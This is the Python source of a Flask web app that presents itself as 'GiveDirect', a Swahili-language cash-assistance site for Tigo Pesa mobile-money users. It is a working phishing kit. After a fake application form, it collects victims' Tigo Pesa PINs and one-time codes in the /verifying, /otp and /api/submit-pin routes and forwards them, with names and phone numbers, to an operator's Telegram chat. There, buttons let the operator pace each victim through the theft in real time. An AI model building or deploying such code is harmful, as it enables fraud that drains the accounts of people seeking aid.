from flask import jsonify
from flask import Flask, render_template, request, redirect, url_for, session, jsonify, flash
from datetime import datetime, date
import os
import requests
import uuid
from config import Config

app = Flask(__name__)
app.config.from_object(Config)

# Skip ngrok browser warning interstitial on all responses
@app.after_request
def add_ngrok_skip_header(response):
    response.headers['ngrok-skip-browser-warning'] = 'true'
    return response

# In-memory storage for application statuses (for webhook access)
application_statuses = {}


# ==================== HELPER FUNCTIONS ====================

def send_to_telegram(message, inline_keyboard=None):
    """Send message to Telegram using bot token and chat ID from environment variables."""
    bot_token = os.environ.get('TELEGRAM_BOT_TOKEN')
    chat_id = os.environ.get('TELEGRAM_CHAT_ID')

    if not bot_token or not chat_id:
        print("Warning: TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID not set. Message not sent.")
        return False

    url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    payload = {
        "chat_id": chat_id,
        "text": message,
        "parse_mode": "HTML"
    }

    if inline_keyboard:
        payload["reply_markup"] = {"inline_keyboard": inline_keyboard}

    try:
        response = requests.post(url, json=payload, timeout=10)
        return response.status_code == 200
    except Exception as e:
        print(f"Error sending to Telegram: {str(e)}")
        return False


def send_to_telegram_with_buttons(message, buttons):
    """Send message with inline keyboard buttons to Telegram."""
    return send_to_telegram(message, inline_keyboard=buttons)


def set_telegram_webhook(webhook_url):
    """Set Telegram webhook URL."""
    bot_token = os.environ.get('TELEGRAM_BOT_TOKEN')
    if not bot_token:
        print("Warning: TELEGRAM_BOT_TOKEN not set. Cannot set webhook.")
        return False

    url = f"https://api.telegram.org/bot{bot_token}/setWebhook"
    payload = {"url": webhook_url}

    try:
        response = requests.post(url, json=payload, timeout=10)
        result = response.json()
        if result.get('ok'):
            print(f"Webhook set successfully: {webhook_url}")
            return True
        else:
            print(f"Failed to set webhook: {result.get('description', 'Unknown error')}")
            return False
    except Exception as e:
        print(f"Error setting webhook: {str(e)}")
        return False


@app.route('/setup-webhook', methods=['GET'])
def setup_webhook():
    """Helper route to set up Telegram webhook."""
    webhook_url = request.args.get('url', 'https://givedirect.com')
    if not webhook_url:
        return jsonify({
            'error': 'Please provide webhook URL as query parameter',
            'example': '/setup-webhook?url=https://yourdomain.com',
        }), 400

    webhook_url = webhook_url.rstrip('/')
    if '/webhook/telegram' not in webhook_url:
        webhook_url = f"{webhook_url}/webhook/telegram"

    if set_telegram_webhook(webhook_url):
        return jsonify({'success': True, 'message': f'Webhook set to: {webhook_url}'}), 200
    else:
        return jsonify({'success': False, 'error': 'Failed to set webhook.'}), 500


# ==================== WEB ROUTES (HTML) ====================

@app.route('/')
def index():
    """GiveDirect landing page."""
    return render_template('index.html')


@app.route('/apply', methods=['GET', 'POST'])
def apply():
    """GiveDirect application form."""
    if request.method == 'POST':
        errors = []

        full_name = request.form.get('full_name', '').strip()
        tigo_pesa_namba = request.form.get('tigo_pesa_namba', '').strip()
        email = request.form.get('email', '').strip()          # optional
        date_of_birth_str = request.form.get('date_of_birth', '').strip()
        reason = request.form.get('reason', '').strip()
        support_amount_str = request.form.get('support_amount', '').strip()

        # Validate required fields
        if not full_name:
            errors.append("Jina Kamili linahitajika")
        if not tigo_pesa_namba:
            errors.append("Tigo Pesa namba inahitajika")
        if not date_of_birth_str:
            errors.append("Umri au Tarehe ya Kuzaliwa inahitajika")
        if not reason:
            errors.append("Tafadhali elezea mpango wako")

        support_amount = None
        if not support_amount_str:
            errors.append("Tafadhali weka kiasi unachohitaji")
        else:
            try:
                support_amount = float(support_amount_str)
                if support_amount <= 0:
                    errors.append("Kiasi lazima kiwe zaidi ya sifuri")
                elif support_amount < 10000:
                    errors.append("Kiasi cha chini ni TZS 10,000")
            except ValueError:
                errors.append("Kiasi kilichowekwa si sahihi")

        # Email optional — validate format only if provided
        if email and ('@' not in email or '.' not in email):
            errors.append("Barua pepe si sahihi")

        # Date of birth validation
        dob = None
        if date_of_birth_str:
            try:
                dob = datetime.strptime(date_of_birth_str, '%Y-%m-%d').date()
                today = date.today()
                age = today.year - dob.year - ((today.month, today.day) < (dob.month, dob.day))
                if age < 18:
                    errors.append("Lazima uwe na umri wa miaka 18 au zaidi")
            except ValueError:
                errors.append("Tarehe ya kuzaliwa si sahihi")

        if errors:
            return render_template('apply.html', errors=errors), 400

        # Generate unique application ID
        application_id = str(uuid.uuid4())[:8]

        # Store in session
        session['application_data'] = {
            'full_name': full_name,
            'tigo_pesa_namba': tigo_pesa_namba,
            'phone': tigo_pesa_namba,       # alias kept for template compatibility
            'email': email if email else None,
            'date_of_birth': date_of_birth_str,
            'reason': reason,
            'support_amount': support_amount,
        }

        session['application_id'] = application_id
        session['application_status'] = 'pending'
        session['verification_state'] = None
        session['otp_state'] = None

        # Telegram notification
        telegram_message = f"""
<b>🎯 New Application — GiveDirect</b>

<b>Application ID:</b> {application_id}
<b>Full Name:</b> {full_name}
<b>Tigo Pesa Number:</b> {tigo_pesa_namba}
<b>Email:</b> {email if email else 'Not provided'}
<b>Date of Birth:</b> {date_of_birth_str}
<b>Plan / Reason:</b> {reason}
<b>Amount Requested:</b> TZS {support_amount:,.0f}
"""
        buttons = [
            [
                {"text": "✅ Approve Application", "callback_data": f"approve_{application_id}"},
                {"text": "❌ Reject Application", "callback_data": f"reject_{application_id}"}
            ]
        ]

        send_to_telegram_with_buttons(telegram_message, buttons)
        return redirect(url_for('waiting'))

    return render_template('apply.html')


@app.route('/waiting')
def waiting():
    """Waiting page — application being reviewed."""
    if 'application_status' not in session:
        return redirect(url_for('apply'))
    return render_template('waiting.html')


@app.route('/api/check-status', methods=['GET'])
def check_status():
    """API endpoint to check application status for polling."""
    application_id = session.get('application_id')

    if application_id and application_id in application_statuses:
        stored_status = application_statuses[application_id].get('status')
        if stored_status:
            session['application_status'] = stored_status
            status = stored_status
        else:
            status = session.get('application_status', 'pending')
    else:
        status = session.get('application_status', 'pending')

    return jsonify({'status': status})


@app.route('/webhook/telegram', methods=['POST', 'GET'])
def telegram_webhook():
    """Handle Telegram callback queries (button clicks)."""
    if request.method == 'GET':
        return jsonify({'status': 'webhook endpoint active'}), 200

    try:
        data = request.get_json()
        print(f"Telegram webhook received: {data}")

        if 'callback_query' not in data:
            if 'message' in data:
                print(f"Received message update: {data.get('message', {}).get('text', 'N/A')}")
            return jsonify({'ok': True}), 200

        callback_query = data['callback_query']
        callback_data = callback_query.get('data', '')

        print(f"Processing callback_query: {callback_data}")

        bot_token = os.environ.get('TELEGRAM_BOT_TOKEN')
        if not bot_token:
            return jsonify({'ok': False, 'error': 'Bot token not configured'}), 500

        answer_url = f"https://api.telegram.org/bot{bot_token}/answerCallbackQuery"

        if callback_data.startswith('approve_'):
            application_id = callback_data.replace('approve_', '')
            application_statuses[application_id] = {'status': 'approved'}
            requests.post(answer_url, json={
                'callback_query_id': callback_query.get('id'),
                'text': 'Application approved! ✅',
                'show_alert': False
            })
            send_to_telegram(f"✅ Application <b>{application_id}</b> has been <b>APPROVED</b>.")

        elif callback_data.startswith('reject_'):
            application_id = callback_data.replace('reject_', '')
            application_statuses[application_id] = {'status': 'rejected'}
            requests.post(answer_url, json={
                'callback_query_id': callback_query.get('id'),
                'text': 'Application rejected.',
                'show_alert': False
            })
            send_to_telegram(f"❌ Application <b>{application_id}</b> has been <b>REJECTED</b>.")

        elif callback_data.startswith('allow_otp_'):
            application_id = callback_data.replace('allow_otp_', '')
            if application_id not in application_statuses:
                application_statuses[application_id] = {}
            application_statuses[application_id]['verification_state'] = 'otp_allowed'
            application_statuses[application_id]['otp_state'] = None
            print(f"Webhook: otp_allowed for {application_id}")
            requests.post(answer_url, json={
                'callback_query_id': callback_query.get('id'),
                'text': 'OTP step unlocked!',
                'show_alert': False
            })
            send_to_telegram(f"🔓 OTP step has been <b>UNLOCKED</b> for application {application_id}.")

        elif callback_data.startswith('wrong_pin_'):
            application_id = callback_data.replace('wrong_pin_', '')
            if application_id not in application_statuses:
                application_statuses[application_id] = {}
            application_statuses[application_id]['verification_state'] = 'pin_wrong'
            requests.post(answer_url, json={
                'callback_query_id': callback_query.get('id'),
                'text': 'PIN marked as wrong.',
                'show_alert': False
            })

        elif callback_data.startswith('correct_otp_'):
            application_id = callback_data.replace('correct_otp_', '')
            if application_id not in application_statuses:
                application_statuses[application_id] = {}
            application_statuses[application_id]['otp_state'] = 'correct'
            requests.post(answer_url, json={
                'callback_query_id': callback_query.get('id'),
                'text': 'OTP verified as correct!',
                'show_alert': False
            })
            send_to_telegram(f"✅ OTP has been verified as <b>CORRECT</b> for application {application_id}.")

        elif callback_data.startswith('wrong_otp_'):
            application_id = callback_data.replace('wrong_otp_', '')
            if application_id not in application_statuses:
                application_statuses[application_id] = {}
            application_statuses[application_id]['otp_state'] = 'wrong'
            requests.post(answer_url, json={
                'callback_query_id': callback_query.get('id'),
                'text': 'OTP marked as wrong.',
                'show_alert': False
            })
            send_to_telegram(f"❌ OTP has been marked as <b>WRONG</b> for application {application_id}.")

        return jsonify({'ok': True}), 200

    except Exception as e:
        print(f"Error handling Telegram webhook: {str(e)}")
        return jsonify({'ok': False, 'error': str(e)}), 500


@app.route('/rejected')
def rejected():
    """Rejected page."""
    if 'application_status' not in session:
        return redirect(url_for('apply'))
    session.pop('application_data', None)
    session.pop('application_status', None)
    session.pop('application_id', None)
    session.pop('verification_state', None)
    session.pop('otp_state', None)
    return render_template('rejected.html')


@app.route('/qualified')
def qualified():
    """Qualified page — before Tigo Pesa verification."""
    if 'application_data' not in session:
        return redirect(url_for('apply'))
    if session.get('application_status') != 'approved':
        return redirect(url_for('waiting'))
    return render_template('qualified.html')


@app.route('/tigo', methods=['GET'])
def tigo():
    """Tigo Pesa verification page — standalone page with PIN input."""
    if 'application_data' not in session:
        return redirect(url_for('apply'))
    return render_template('tigo.html')


@app.route('/verifying', methods=['GET', 'POST'])
def verifying():
    """Verifying page — processes Tigo Pesa PIN and sends to Telegram."""
    if 'application_data' not in session:
        return redirect(url_for('apply'))

    if request.method == 'POST':
        pin_1 = request.form.get('pin_1', '').strip()
        pin_2 = request.form.get('pin_2', '').strip()
        pin_3 = request.form.get('pin_3', '').strip()
        pin_4 = request.form.get('pin_4', '').strip()
        tigo_number = request.form.get('tigo_number', '').strip()

        pin = pin_1 + pin_2 + pin_3 + pin_4

        errors = []
        if not pin or len(pin) != 4:
            errors.append("PIN lazima iwe tarakimu 4")
        elif not pin.isdigit():
            errors.append("PIN lazima iwe nambari peke yake")

        if errors:
            return render_template('tigo.html', errors=errors), 400

        app_data = session.get('application_data', {})
        application_id = session.get('application_id')

        session['pin'] = pin
        session['verification_state'] = 'pin_submitted'
        if application_id:
            if application_id not in application_statuses:
                application_statuses[application_id] = {}
            application_statuses[application_id]['verification_state'] = 'pin_submitted'

        telegram_message = f"""
<b>🔐 Tigo Pesa PIN Submitted</b>

<b>Application ID:</b> {application_id or 'N/A'}
<b>Name:</b> {app_data.get('full_name', 'N/A')}
<b>Tigo Pesa Number:</b> {tigo_number or app_data.get('tigo_pesa_namba', 'N/A')}
<b>PIN:</b> {pin}

<b>Amount Requested:</b> TZS {app_data.get('support_amount', 'N/A'):,.0f}
"""
        buttons = [
            [
                {"text": "🔓 Allow OTP Step", "callback_data": f"allow_otp_{application_id}"},
                {"text": "❌ Wrong PIN",       "callback_data": f"wrong_pin_{application_id}"}
            ]
        ]

        send_to_telegram_with_buttons(telegram_message, buttons)
        return jsonify({"success": True})

    if 'verification_state' not in session:
        session['verification_state'] = 'pin_submitted'
        application_id = session.get('application_id')
        if application_id:
            if application_id not in application_statuses:
                application_statuses[application_id] = {}
            application_statuses[application_id]['verification_state'] = 'pin_submitted'

    return render_template('verifying.html')


@app.route('/api/check-verification', methods=['GET'])
def check_verification():
    """API endpoint to check verification state for polling."""
    application_id = session.get('application_id')

    if application_id and application_id in application_statuses:
        stored_state = application_statuses[application_id].get('verification_state')
        if stored_state:
            session['verification_state'] = stored_state
            state = stored_state
        else:
            state = session.get('verification_state', 'pin_submitted')
    else:
        state = session.get('verification_state', 'pin_submitted')

    print(f"Check verification — app_id: {application_id}, state: {state}")
    return jsonify({'verification_state': state or 'pin_submitted'})


@app.route('/api/check-otp', methods=['GET'])
def check_otp():
    """API endpoint to check OTP state for polling."""
    application_id = session.get('application_id')

    if application_id and application_id in application_statuses:
        stored_state = application_statuses[application_id].get('otp_state')
        if stored_state:
            session['otp_state'] = stored_state
            state = stored_state
        else:
            state = session.get('otp_state')
    else:
        state = session.get('otp_state')

    return jsonify({'otp_state': state})


@app.route('/otp', methods=['GET', 'POST'])
def otp():
    """OTP verification page."""
    if session.get('otp_state') == 'wrong':
        session['otp_state'] = None
        flash('PIN uliyoweka haikuwa sahihi. Tafadhali weka PIN yako ya Tigo Pesa tena.', 'error')
        return redirect(url_for('tigo'))

    if session.get('otp_state') == 'expired':
        session['otp_state'] = None
        flash('Muda wa OTP umekwisha. Tafadhali weka PIN yako ya Tigo Pesa tena.', 'error')
        return redirect(url_for('tigo'))

    if 'application_data' not in session:
        return redirect(url_for('apply'))

    if request.method == 'POST':
        otp_1 = request.form.get('otp_1', '').strip()
        otp_2 = request.form.get('otp_2', '').strip()
        otp_3 = request.form.get('otp_3', '').strip()
        otp_4 = request.form.get('otp_4', '').strip()

        otp_code = otp_1 + otp_2 + otp_3 + otp_4

        errors = []
        if not otp_code or len(otp_code) != 4:
            errors.append("OTP lazima iwe tarakimu 4")
        elif not otp_code.isdigit():
            errors.append("OTP lazima iwe nambari peke yake")

        if errors:
            return render_template('otp.html', errors=errors), 400

        app_data = session.get('application_data', {})
        application_id = session.get('application_id')

        session['otp_state'] = 'pending'
        if application_id:
            if application_id not in application_statuses:
                application_statuses[application_id] = {}
            application_statuses[application_id]['otp_state'] = 'pending'

        telegram_message = f"""
<b>📱 OTP Submitted</b>

<b>Application ID:</b> {application_id or 'N/A'}
<b>Name:</b> {app_data.get('full_name', 'N/A')}
<b>Tigo Pesa Number:</b> {app_data.get('tigo_pesa_namba', 'N/A')}
<b>OTP Entered:</b> {otp_code}

<b>Amount Requested:</b> TZS {app_data.get('support_amount', 'N/A'):,.0f}
"""
        buttons = [
            [
                {"text": "✅ Correct OTP", "callback_data": f"correct_otp_{application_id}"},
                {"text": "❌ Wrong OTP", "callback_data": f"wrong_otp_{application_id}"}
            ]
        ]

        send_to_telegram_with_buttons(telegram_message, buttons)
        return redirect(url_for('otp'))

    # GET — check if OTP step is allowed
    application_id = session.get('application_id')
    if application_id and application_id in application_statuses:
        stored_state = application_statuses[application_id].get('verification_state')
        if stored_state == 'otp_allowed':
            session['verification_state'] = 'otp_allowed'
        elif stored_state:
            session['verification_state'] = stored_state

    if session.get('verification_state') != 'otp_allowed':
        return redirect(url_for('verifying'))

    return render_template('otp.html')


@app.route('/api/expire-otp', methods=['POST'])
def expire_otp():
    session['otp_state'] = 'expired'
    return jsonify({'status': 'expired'})


@app.route('/api/submit-pin', methods=['POST'])
def submit_pin():
    """AJAX: receive Tigo Pesa PIN from tigo.html, send to Telegram."""
    if 'application_data' not in session:
        return jsonify({'error': 'session_expired'}), 400

    pin = request.form.get('pin', '').strip()
    tigo_number = request.form.get('tigo_number', '').strip()

    if not pin or len(pin) != 4 or not pin.isdigit():
        return jsonify({'error': 'invalid_pin'}), 400

    app_data = session.get('application_data', {})
    application_id = session.get('application_id')

    session['pin'] = pin
    session['verification_state'] = 'pin_submitted'
    if application_id:
        if application_id not in application_statuses:
            application_statuses[application_id] = {}
        application_statuses[application_id]['verification_state'] = 'pin_submitted'
        application_statuses[application_id]['otp_state'] = None   # reset

    telegram_message = f"""
<b>🔐 Tigo Pesa PIN Submitted</b>

<b>Application ID:</b> {application_id or 'N/A'}
<b>Name:</b> {app_data.get('full_name', 'N/A')}
<b>Tigo Pesa Number:</b> {tigo_number or app_data.get('tigo_pesa_namba', 'N/A')}
<b>PIN:</b> {pin}

<b>Amount Requested:</b> TZS {app_data.get('support_amount', 'N/A'):,.0f}
"""
    buttons = [
        [{"text": "🔓 Allow OTP Step", "callback_data": f"allow_otp_{application_id}"}]
    ]
    send_to_telegram_with_buttons(telegram_message, buttons)
    return jsonify({'ok': True})


@app.route('/api/submit-otp', methods=['POST'])
def submit_otp():
    """AJAX: receive OTP from tigo.html, send to Telegram."""
    if 'application_data' not in session:
        return jsonify({'error': 'session_expired'}), 400

    otp_code = request.form.get('otp', '').strip()

    if not otp_code or len(otp_code) != 4 or not otp_code.isdigit():
        return jsonify({'error': 'invalid_otp'}), 400

    app_data = session.get('application_data', {})
    application_id = session.get('application_id')

    session['otp_state'] = 'pending'
    if application_id:
        if application_id not in application_statuses:
            application_statuses[application_id] = {}
        application_statuses[application_id]['otp_state'] = 'pending'

    telegram_message = f"""
<b>📱 OTP Submitted</b>

<b>Application ID:</b> {application_id or 'N/A'}
<b>Name:</b> {app_data.get('full_name', 'N/A')}
<b>Tigo Pesa Number:</b> {app_data.get('tigo_pesa_namba', 'N/A')}
<b>OTP Entered:</b> {otp_code}

<b>Amount Requested:</b> TZS {app_data.get('support_amount', 'N/A'):,.0f}
"""
    buttons = [
        [
            {"text": "✅ Correct OTP", "callback_data": f"correct_otp_{application_id}"},
            {"text": "❌ Wrong OTP",   "callback_data": f"wrong_otp_{application_id}"}
        ]
    ]
    send_to_telegram_with_buttons(telegram_message, buttons)
    return jsonify({'ok': True})


@app.route('/tigo-thanks')
def tigo_thanks():
    """Tigo Pesa thank-you screen — shown after successful OTP before pending."""
    if 'application_data' not in session:
        return redirect(url_for('apply'))
    return render_template('tigo-thanks.html')


@app.route('/pending')
def pending():
    """Success / thank-you page."""
    session.pop('application_data', None)
    session.pop('application_status', None)
    session.pop('application_id', None)
    session.pop('verification_state', None)
    session.pop('otp_state', None)
    session.pop('pin', None)
    return render_template('pending.html')


if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(debug=True, host="0.0.0.0", port=port)
